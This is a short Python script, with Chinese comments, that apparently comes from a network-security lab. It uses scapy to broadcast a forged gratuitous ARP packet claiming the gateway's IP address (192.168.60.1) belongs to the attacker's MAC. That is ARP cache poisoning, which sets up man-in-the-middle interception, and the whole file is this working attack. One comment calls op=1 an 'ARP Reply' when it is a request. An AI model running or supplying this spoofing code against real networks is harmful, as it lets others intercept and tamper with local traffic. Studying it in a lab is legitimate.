from scapy.arch import get_if_hwaddr
from scapy.layers.l2 import getmacbyip, Ether, ARP
from scapy.sendrecv import sendp

IP_B = "192.168.60.1"  # 网关B的IP地址

iface = "eth0"

MAC_M = get_if_hwaddr(iface)  # 攻击者M的MAC地址

print(f"MAC_M: {MAC_M}")

ether = Ether(src=MAC_M, dst="ff:ff:ff:ff:ff:ff")  # 广播免费ARP报文

arp = ARP()  # 构造免费ARP报文
arp.op = 1  # ARP Reply
arp.hwsrc = MAC_M  # 伪造发送方MAC是攻击者M
arp.psrc = IP_B  # 伪造发送方IP是网关B
arp.hwdst = "ff:ff:ff:ff:ff:ff"  # 目标MAC地址是广播地址
arp.pdst = IP_B  # 目标也是网关B

pkt = ether / arp

print("[*] Sending gratuitous ARP...")
sendp(pkt, iface=iface, verbose=False)
